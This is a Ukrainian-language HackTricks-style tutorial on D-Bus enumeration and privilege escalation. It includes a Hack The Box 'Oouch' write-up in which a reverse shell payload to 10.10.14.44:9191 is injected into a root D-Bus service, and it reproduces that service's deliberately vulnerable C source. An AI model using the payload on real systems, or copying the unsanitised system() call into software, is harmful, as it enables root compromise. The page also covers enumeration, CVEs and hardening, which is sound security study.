# <span class="translation-source-anchor" id="перелік-d-bus-і-підвищення-привілеїв-через-інєкцію-команд"></span><span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>Перелічення D-Bus і підвищення привілеїв через ін’єкцію команд

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="перелік-через-gui"></span><span class="translation-source-anchor" id="gui-enumeration"></span>**Перелічення за допомогою графічного інтерфейсу**

У середовищах робочого столу Ubuntu D-Bus використовується як посередник для міжпроцесної взаємодії (IPC). В Ubuntu одночасно працюють кілька шин повідомлень: системна шина, яку переважно використовують **привілейовані служби для надання сервісів, потрібних у всій системі**, і шина сеансу для кожного користувача, який увійшов до системи, через яку доступні сервіси, потрібні лише цьому користувачеві. Основну увагу тут приділено системній шині, оскільки вона пов’язана зі службами, що працюють із вищими привілеями (наприклад, root), а наша мета — підвищити привілеї. В архітектурі D-Bus кожна шина сеансу має «маршрутизатор», який перенаправляє повідомлення клієнтів до відповідних служб на основі вказаної клієнтами адреси служби, з якою вони хочуть взаємодіяти.<sup>[[1]](#references)</sup>

Служби в D-Bus визначаються **об’єктами** та **інтерфейсами**, які вони надають. Об’єкти можна порівняти з екземплярами класів у звичайних об’єктно-орієнтованих мовах: кожен екземпляр однозначно визначається **шляхом до об’єкта**. Цей шлях, подібний до шляху у файловій системі, однозначно визначає кожен об’єкт, який надає служба. Ключовим для дослідження є інтерфейс **org.freedesktop.DBus.Introspectable**, який містить єдиний метод — Introspect. Цей метод повертає XML-подання підтримуваних об’єктом методів, сигналів і властивостей; тут увагу зосереджено на методах, а властивості та сигнали не розглядаються.

Для взаємодії з інтерфейсом D-Bus використовувалися два інструменти: інструмент командного рядка **gdbus**, за допомогою якого зручно викликати в скриптах методи, доступні через D-Bus, і [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), інструмент із графічним інтерфейсом, написаний на Python, для перелічення служб, доступних на кожній шині, та відображення об’єктів, що містяться в кожній службі.

```bash
sudo apt-get install d-feet
```

Якщо ви перевіряєте **шину сеансу**, спочатку з’ясуйте її поточну адресу:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

На першому зображенні показано служби, зареєстровані в системній шині D-Bus; після натискання кнопки System Bus окремо виділено **org.debin.apt**. D-Feet запитує в цієї служби об’єкти й відображає інтерфейси, методи, властивості та сигнали вибраних об’єктів, як показано на другому зображенні. Також наведено сигнатуру кожного методу.

Варто звернути увагу на відображення **ідентифікатора процесу (pid)** та **командного рядка** служби: це допомагає з’ясувати, чи працює вона з підвищеними привілеями, що важливо для цього дослідження.

**D-Feet також дає змогу викликати методи**: користувачі можуть вводити вирази Python як параметри, а D-Feet перетворює їх на типи D-Bus перед передаванням службі.

Однак зауважте, що **деякі методи вимагають автентифікації**, перш ніж дозволять нам їх викликати. Ми не розглядатимемо ці методи, оскільки наша мета — підвищити свої привілеї, не маючи облікових даних.

Також зауважте, що деякі служби запитують в іншої служби D-Bus під назвою org.freedeskto.PolicyKit1, чи слід дозволяти користувачеві виконувати певні дії.

## <span class="translation-source-anchor" id="перерахування-командного-рядка"></span><span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Перелік через командний рядок**

### <span class="translation-source-anchor" id="list-service-objects"></span>Список об’єктів служби

Список відкритих інтерфейсів D-Bus можна отримати за допомогою:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

Служби, позначені як **`(activatable)`**, становлять особливий інтерес, оскільки вони **ще не запущені**, але запит через шину може запустити їх за потреби. Не зупиняйтеся на `busctl list`; зіставте ці назви з фактичними виконуваними файлами, які ці служби запускатимуть.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

Це дає змогу швидко з’ясувати, який шлях `Exec=` буде запущено для імені, що підтримує активацію, і від імені якого користувача. Якщо бінарний файл або ланцюжок його виконання захищено неналежним чином, навіть неактивний сервіс може стати шляхом до підвищення привілеїв.

Для привілейованого сервісу запису образів на USB зіставте його ім’я в системній шині з **чинною** політикою для дії запису образу. Застаріле правило постачальника може надавати адміністративній групі Unix `ResultActive=yes` без запиту пароля; перевірте, що поточний обліковий запис належить до цієї групи, сеанс активний, правило справді завантажено й не перевизначено, а встановлений допоміжний компонент досі приймає шляхи джерела та призначення, вибрані користувачем, який його викликає. Самого дескриптора сервісу або старої версії пакета недостатньо, щоб довести можливість довільного доступу до файлів. Відсутність дескриптора активації також не виключає, що сервіс уже запущено. Перевірте встановлені файли політики та сервісу, не викликаючи метод запису образу; див. [початковий аналіз сервісу](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/).

#### <span class="translation-source-anchor" id="connections"></span>З’єднання

[З Вікіпедії:](https://en.wikipedia.org/wiki/D-Bus) Коли процес встановлює з’єднання із шиною, шина призначає цьому з’єднанню спеціальне ім’я в шині, яке називається _унікальним іменем з’єднання_. Імена в шині цього типу незмінні — гарантовано, що вони не зміняться, доки існує з’єднання. Що важливіше, їх не можна повторно використовувати протягом часу існування шини. Це означає, що жодному іншому з’єднанню із цією шиною ніколи не буде призначено таке унікальне ім’я з’єднання, навіть якщо той самий процес закриє з’єднання із шиною та створить нове. Унікальні імена з’єднань легко впізнати, оскільки вони починаються із символу двокрапки, який в інших випадках заборонений.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="інформація-про-обєкт-служби"></span><span class="translation-source-anchor" id="service-object-info"></span>Інформація про об’єкт сервісу

Потім можна отримати деяку інформацію про інтерфейс за допомогою:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Також зіставте назву шини з її юнітом `systemd` і шляхом до виконуваного файлу:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

Це дає відповідь на важливе для підвищення привілеїв практичне запитання: **якщо виклик методу завершиться успішно, який саме виконуваний файл і юніт виконають дію?**

### <span class="translation-source-anchor" id="перелічіть-інтерфейси-обєкта-служби"></span><span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Перелік інтерфейсів об’єкта служби

Для цього потрібно мати достатні права.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Інтроспекція інтерфейсу об’єкта служби

Зверніть увагу, що в цьому прикладі було вибрано останній виявлений інтерфейс за допомогою параметра `tree` (_див. попередній розділ_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

Зверніть увагу на метод `.Block` інтерфейсу `htb.oouch.Block` (саме він нас цікавить). Символ «s» в інших стовпцях може означати, що очікується рядок.

Перш ніж пробувати щось небезпечне, спочатку перевірте **орієнтований на читання** або інший метод із низьким ризиком. Це дає змогу чітко розрізнити три випадки: неправильний синтаксис, метод доступний, але у виклику відмовлено, або метод доступний і виклик дозволено.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="зіставлення-методів-d-bus-із-політиками-та-діями"></span><span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>Зіставте методи D-Bus із політиками та діями

Інтроспекція показує, **що** ви можете викликати, але не пояснює, **чому** виклик дозволено або заборонено. Для аналізу можливостей підвищення привілеїв зазвичай потрібно перевірити **три рівні разом**:

1. **Метадані активації** (файли `.service` або `SystemdService=`), щоб з’ясувати, який бінарний файл і який юніт насправді запускатимуться.
2. **XML-політики D-Bus** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`), щоб з’ясувати, кому дозволено `own`, `send_destination` або `receive_sender`.
3. **Файли дій Polkit** (`/usr/share/polkit-1/actions/*.policy`), щоб з’ясувати стандартну модель авторизації (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`).

Корисні команди:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

**Не** припускайте, що кожному методу D-Bus відповідає рівно одна дія Polkit. Один і той самий метод може вибирати різні дії залежно від об’єкта, який змінюється, або контексту виконання. Тому практичний порядок роботи такий:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` і пошук у відповідних файлах `.policy` за допомогою grep
3. перевірки з низьким ризиком на працюючій системі за допомогою `busctl call`, `gdbus call` або `dbusmap --enable-probes --null-agent`

Проксі-сервіси та служби сумісності потребують особливої уваги. **Проксі, що працює від імені root** і пересилає запити іншій службі D-Bus через власне попередньо встановлене з’єднання, може ненавмисно призвести до того, що серверна служба вважатиме кожен запит таким, що надходить від UID 0, якщо особу початкового відправника не перевірити повторно.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="інтерфейс-моніторингузахоплення"></span><span class="translation-source-anchor" id="monitorcapture-interface"></span>Інтерфейс моніторингу/перехоплення

За наявності достатніх привілеїв (самих лише привілеїв `send_destination` і `receive_sender` недостатньо) ви можете **відстежувати обмін даними через D-Bus**.

Щоб **відстежувати** **обмін даними**, потрібно мати права **root.** Якщо проблеми виникають навіть із правами root, перегляньте [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) і [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> Якщо ви знаєте, як налаштувати конфігураційний файл D-Bus, щоб **дозволити користувачам без прав root перехоплювати** обмін даними, будь ласка, **зв’яжіться зі мною**!

Різні способи моніторингу:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

У наведеному нижче прикладі відстежується інтерфейс `htb.oouch.Block`, а **повідомлення «**_**lalalalal**_**» надсилається через miscommunication**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Ви можете використати `capture` замість `monitor`, щоб зберегти результати у файлі формату **pcapng**, який можна відкрити у Wireshark:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="фільтрування-зайвого-шуму"></span><span class="translation-source-anchor" id="filtering-all-the-noise"></span>Відфільтровування зайвого <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

Якщо шиною передається надто багато інформації, задайте правило відповідності ось так:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

Можна вказати кілька правил. Якщо повідомлення відповідає _будь-якому_ з них, його буде виведено. Наприклад:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

Додаткову інформацію про синтаксис правил відповідності див. у [документації D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html).<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="більше"></span><span class="translation-source-anchor" id="more"></span>Додатково

`busctl` має ще більше можливостей — [**ознайомтеся з усіма ними тут**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**Вразливий сценарій**

Як користувач **qtc на хості "oouch" від HTB** ви можете знайти **неочікуваний конфігураційний файл D-Bus** за шляхом _/etc/dbus-1/system.d/htb.oouch.Block.conf_:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Зверніть увагу на попередню конфігурацію: **щоб надсилати й отримувати інформацію** через це з’єднання D-BUS, потрібно бути користувачем `root` або `www-data`.

Як користувач **qtc** у Docker-контейнері **aeb4525789d8** ви можете знайти код, пов’язаний із D-Bus, у файлі _/code/oouch/routes.py._ Ось фрагмент коду, який нас цікавить:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Як бачите, відбувається **підключення до інтерфейсу D-Bus**, а функції **"Block"** передається "client_ip".

На іншому боці з’єднання D-Bus працює скомпільований бінарний файл, написаний мовою C. Цей код **очікує** в з’єднанні D-Bus **на IP-адресу та викликає iptables через функцію `system`**, щоб заблокувати передану IP-адресу.\
**Виклик `system` навмисно вразливий до ін’єкції команд**, тому таке корисне навантаження створить зворотну оболонку: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="скористайтеся-цим"></span><span class="translation-source-anchor" id="exploit-it"></span>Експлуатація

Наприкінці цієї сторінки наведено **повний код застосунку D-Bus мовою C**. У рядках 91–97 можна побачити, **як `D-Bus object path`** **і `interface name`** **зареєстровано**. Ця інформація знадобиться для надсилання даних через з’єднання D-Bus:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Також у рядку 57 можна побачити, що **єдиний зареєстрований метод** для цього зв’язку через D-Bus називається `Block`(_**Саме тому в наступному розділі пейлоади надсилатимуться об’єкту сервісу `htb.oouch.Block`, інтерфейсу `/htb/oouch/Block` і методу з назвою `Block`**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

Наведений нижче код Python надішле пейлоад через з’єднання D-Bus до методу `Block` за допомогою `block_iface.Block(runme)` (_зверніть увагу, що його було взято з попереднього фрагмента коду_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-та-dbus-send"></span><span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl і dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` — це інструмент для надсилання повідомлень до «Message Bus»
- Message Bus — програмне забезпечення, яке допомагає системам обмінюватися даними між застосунками. Воно пов’язане з Message Queue (де повідомлення впорядковані в послідовності), але в Message Bus повідомлення надсилаються за моделлю підписки, причому дуже швидко.
- Параметр «-system» вказує, що це системне повідомлення, а не повідомлення сеансу (яке використовується за замовчуванням).
- Параметр «–print-reply» використовується для належного виведення нашого повідомлення та отримання будь-яких відповідей у зрозумілому для людини форматі.
- «–dest=Dbus-Interface-Block» — адреса інтерфейсу Dbus.
- «–string:» — тип повідомлення, яке ми хочемо надіслати інтерфейсу. Існує кілька форматів надсилання повідомлень, зокрема double, bytes, booleans, int і objpath. Серед них «object path» корисний, коли ми хочемо передати інтерфейсу Dbus шлях до файлу. У цьому випадку можна використати спеціальний файл (FIFO), щоб передати інтерфейсу команду під виглядом файлу. «string:;» — це повторний виклик шляху до об’єкта, де ми розміщуємо файл/команду зворотної оболонки FIFO.

_Зверніть увагу, що в `htb.oouch.Block.Block` перша частина (`htb.oouch.Block`) посилається на об’єкт служби, а остання частина (`.Block`) — на назву методу._

### <span class="translation-source-anchor" id="c-code"></span>Код C

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="допоміжні-засоби-для-автоматизованого-переліку-2023-2025"></span><span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Допоміжні інструменти автоматизованого переліку (2023–2025)

Ручне дослідження великої поверхні атаки D-Bus за допомогою `busctl`/`gdbus` швидко стає виснажливим. Дві невеликі утиліти з відкритим вихідним кодом, випущені протягом останніх кількох років, можуть пришвидшити роботу під час операцій red team або CTF:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap («Nmap для D-Bus»)
* Автор: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* Написана мовою C; один статично скомпонований бінарний файл (<50 kB), який обходить усі шляхи об’єктів, отримує XML `Introspect` і зіставляє їх із PID/UID процесу-власника.<sup>[[5]](#references)</sup>
* Корисні прапорці:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* Інструмент позначає незахищені загальновідомі імена за допомогою `!`, миттєво виявляючи служби, які можна *захопити* (перебрати контроль над ними), або виклики методів, доступні з оболонки без привілеїв.

### uptux.py
* Автор: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Скрипт, написаний лише на Python, який шукає шляхи, *доступні для запису*, у юнітах systemd **та** файли політик D-Bus із надмірно широкими дозволами (наприклад, `send_destination="*"`).<sup>[[6]](#references)</sup>
* Швидкий спосіб використання:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* Модуль D-Bus перевіряє наведені нижче каталоги та виділяє всі служби, які звичайний користувач може підмінити або перехопити:
  * `/etc/dbus-1/system.d/` і `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (перевизначення від постачальника)

---

## <span class="translation-source-anchor" id="помітні-помилки-d-bus-що-дають-змогу-підвищити-привілеї-20242025"></span><span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Відомі вразливості D-Bus, що дають змогу підвищити привілеї (2024-2025)

Відстеження нещодавно опублікованих CVE допомагає виявляти подібні небезпечні шаблони у власному коді. Ось два показові нещодавні приклади:<sup>[[2]](#references)[[3]](#references)</sup>

| Рік | CVE | Компонент | Першопричина | Урок для атакувальника |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | Служба, що працювала з правами root, надавала інтерфейс D-Bus, конфігурацію якого могли змінювати непривілейовані користувачі, зокрема завантажувати керовану атакувальником поведінку макросів. | Якщо демон надає **керування пристроями/профілями/конфігурацією** через системну шину, розглядайте можливість змінювати конфігурацію та функції макросів як засоби виконання коду, а не просто як «налаштування». |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | Проксі сумісності, що працював з правами root, пересилав запити до внутрішніх служб, не зберігаючи контекст безпеки початкового виклику, тому внутрішні служби вважали, що запит надходить від проксі з UID 0. | Розглядайте D-Bus-служби типу **проксі / міст / шар сумісності** як окремий клас вразливостей: якщо вони передають привілейовані виклики, перевіряйте, як UID виклику та контекст Polkit передаються внутрішній службі. |

Ознаки, на які варто звернути увагу:
1. Служба працює **з правами root на системній шині**.
2. Або **перевірка авторизації відсутня**, або перевіряється **не той суб’єкт**.
3. Доступний для виклику метод зрештою змінює стан системи: встановлює пакети, змінює користувачів або групи, конфігурацію завантажувача чи профілі пристроїв, записує файли або безпосередньо виконує команди.

Використайте `dbusmap --enable-probes` або перевірте вручну за допомогою `busctl call`, чи можна викликати метод, а потім вивчіть XML-політику служби та дії Polkit, щоб з’ясувати, **який саме суб’єкт** проходить авторизацію.

---

## <span class="translation-source-anchor" id="швидкі-заходи-для-посилення-захисту-та-виявлення"></span><span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Швидкі кроки для посилення захисту та виявлення

* Шукайте політики, що дозволяють запис усім користувачам або відкривають *send/receive* для всіх:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* Вимагайте Polkit для небезпечних методів – навіть проксі, що працюють від імені *root*, мають передавати PID *викликувача* до `polkit_authority_check_authorization_sync()`, а не власний.
* Знижуйте привілеї довготривалих допоміжних процесів (використовуйте `sd_pid_get_owner_uid()`, щоб перемикати простори імен після підключення до шини).
* Якщо ви не можете видалити сервіс, принаймні *обмежте* його окремою групою Unix і обмежте доступ у його XML-політиці.
